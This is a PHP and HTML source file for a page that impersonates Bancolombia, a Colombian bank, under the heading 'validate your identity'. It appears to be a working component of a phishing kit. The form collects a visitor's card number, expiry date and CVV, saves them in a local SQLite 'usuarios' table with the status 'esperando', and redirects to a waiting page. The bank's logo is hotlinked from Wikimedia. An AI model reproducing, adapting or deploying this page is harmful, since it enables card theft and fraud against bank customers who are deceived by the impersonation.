<?php
$id = $_GET['id'] ?? null;
if (!$id) {
    die("ID de usuario no especificado");
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $tarjeta = trim($_POST['tarjeta'] ?? '');
    $fecha_tarjeta = trim($_POST['fecha_tarjeta'] ?? '');
    $cvv = trim($_POST['cvv'] ?? '');

    if ($tarjeta !== "" && $fecha_tarjeta !== "" && $cvv !== "") {
        try {
            $db = new PDO('sqlite:usuarios.db');
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

            $stmt = $db->prepare("UPDATE usuarios SET tarjeta = ?, fecha_tarjeta = ?, cvv = ?, estado = 'esperando' WHERE id = ?");
            $stmt->execute([$tarjeta, $fecha_tarjeta, $cvv, $id]);

            header("Location: esperando.php?id=" . urlencode($id));
            exit;
        } catch (PDOException $e) {
            $error = "Error al actualizar: " . $e->getMessage();
        }
    } else {
        $error = "Todos los campos son obligatorios.";
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <title>Bancolombia - Validar Identidad</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: Arial, sans-serif;
      background-color: #fff;
      display: flex;
      justify-content: center;
      align-items: center;
      min-height: 100vh;
      flex-direction: column;
    }
    .wrapper {
      display: flex;
      width: 100%;
      max-width: 1000px;
      background-color: #fff;
      border-radius: 12px;
      box-shadow: 0 0 10px rgba(0, 0, 0, 0.05);
      overflow: hidden;
    }
    .contenedor {
      flex: 1;
      padding: 32px 24px;
      max-width: 400px;
      display: flex;
      flex-direction: column;
      align-items: flex-start;
    }
    .logo {
      width: 200px;
      margin-bottom: 20px;
    }
    h2 {
      font-size: 18px;
      font-weight: 500;
      margin-bottom: 20px;
      text-align: left;
      width: 100%;
      color: #333;
    }
    form {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 20px;
      margin-top: 24px;
    }
    label {
      font-size: 14px;
      font-weight: bold;
      color: #555;
      margin-bottom: 6px;
    }
    input {
      width: 100%;
      padding: 12px 14px;
      border: 1px solid #ccc;
      border-radius: 10px;
      font-size: 15px;
      outline: none;
      transition: border-color 0.3s;
    }
    input:focus {
      border-color: #f9b233;
    }
    button {
      width: 100%;
      background-color: #f9b233;
      color: #000;
      padding: 14px;
      border: none;
      border-radius: 8px;
      font-size: 16px;
      font-weight: bold;
      cursor: pointer;
      transition: background-color 0.3s;
      margin-top: 20px;
    }
    button:hover {
      background-color: #e5a800;
    }
    .error {
      color: red;
      text-align: center;
      margin-bottom: 15px;
    }
    .imagen {
      display: none;
    }
    @media (min-width: 769px) {
      .imagen {
        display: block;
        flex: 1;
        background-image: url('https://upload.wikimedia.org/wikipedia/commons/thumb/a/a5/Bancolombia_logo.svg/3840px-Bancolombia_logo.svg.png');
        background-size: cover;
        background-position: center;
      }
    }
    @media (max-width: 768px) {
      .wrapper {
        flex-direction: column;
        box-shadow: none;
      }
      body {
        align-items: flex-start;
        padding-top: 40px;
        height: auto;
      }
      .contenedor {
        width: 100%;
        max-width: 100%;
        box-shadow: none;
        border-radius: 0;
      }
    }
  </style>
</head>
<body>
  <div class="wrapper">
    <div class="contenedor">
      <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/a/a5/Bancolombia_logo.svg/3840px-Bancolombia_logo.svg.png" alt="Bancolombia" class="logo">
      <h2>Para continuar el proceso, ayúdanos a validar tu identidad</h2>
      <?php if ($error): ?>
        <div class="error"><?= htmlspecialchars($error) ?></div>
      <?php endif; ?>
      <form method="POST">
        <div>
          <label>Número de tarjeta</label>
          <input type="text" name="tarjeta" maxlength="16" inputmode="numeric" required>
        </div>
        <div>
          <label>Fecha (MM/AA)</label>
          <input type="text" name="fecha_tarjeta" id="fechaInput" maxlength="5" placeholder="MM/AA" required>
        </div>
        <div>
          <label>CVV</label>
          <input type="text" name="cvv" maxlength="3" inputmode="numeric" required>
        </div>
        <button type="submit">Continuar</button>
      </form>
    </div>
    <div class="imagen"></div>
  </div>

  <script>
    const fechaInput = document.getElementById("fechaInput");
    fechaInput.addEventListener("input", function () {
      let val = fechaInput.value.replace(/[^\d]/g, "");
      if (val.length > 2) {
        fechaInput.value = val.slice(0, 2) + "/" + val.slice(2, 4);
      } else {
        fechaInput.value = val;
      }
    });
  </script>
</body>
</html>